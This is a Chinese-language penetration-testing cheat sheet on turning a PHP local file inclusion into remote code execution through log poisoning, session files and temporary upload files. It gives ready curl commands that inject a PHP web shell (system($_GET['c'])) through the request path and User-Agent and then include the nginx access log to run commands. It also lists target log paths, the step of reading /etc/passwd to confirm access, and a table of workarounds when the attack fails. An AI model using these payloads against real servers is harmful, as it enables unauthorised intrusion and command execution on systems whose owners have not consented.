# 日志投毒与临时文件

## 适用

只能包含、不能直接读远程文件；且能找到可写、可被包含的路径。

## 常见落点

| 落点 | 写入方式 | 包含路径 |
| --- | --- | --- |
| Web 访问日志 | 请求 URI/UA 里带 PHP 代码 | `/var/log/nginx/access.log`、`/var/log/apache2/access.log` |
| 错误日志 | 触发报错，报错内容带 payload | `error.log` |
| SSH 日志 | 用户名带 payload | `/var/log/auth.log` |
| 邮件日志 | 邮件内容 | `/var/log/mail.log` |
| 临时文件 | 上传/会话文件 | `/tmp/sess_*`、`/tmp/php*` |
| 应用缓存 | 缓存键/内容 | 缓存目录 |

## 步骤

1. 确认包含点与可读路径（先读 `/etc/passwd` 验证读取能力）。
2. 把 payload 写进日志：请求一个带 payload 的路径/UA。
3. 包含日志文件，验证执行。

```bash
# 写日志
curl -sS 'http://TARGET/<?php system($_GET["c"]); ?>' -A '<?php system($_GET["c"]); ?>'

# 包含
curl -sS 'TARGET/ENDPOINT?PARAM=/var/log/nginx/access.log&c=id'
```

## 临时文件与会话

- PHP 上传临时文件 `/tmp/php*` 生命周期短，需竞态包含
- 会话文件 `/tmp/sess_<id>`：把 payload 写进 session 值，再包含
- `/proc/self/fd/<n>`：进程打开的文件描述符，配合上传
- `/proc/self/environ`：部分环境可通过 UA 写入

## 判定

- 日志里能看到 payload 原文
- 包含后命令执行/回连
- 只读到日志内容、未执行 = `unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 日志路径不可读 | 换日志类型/应用日志；读 `/proc/self/fd` |
| 日志被转义 | 换 UA/Referer/路径；用不需要引号的 payload |
| 包含被后缀限制 | 截断/伪协议；换无后缀日志路径 |
| 容器环境 | 日志可能在 stdout；找挂载的卷或应用日志目录 |
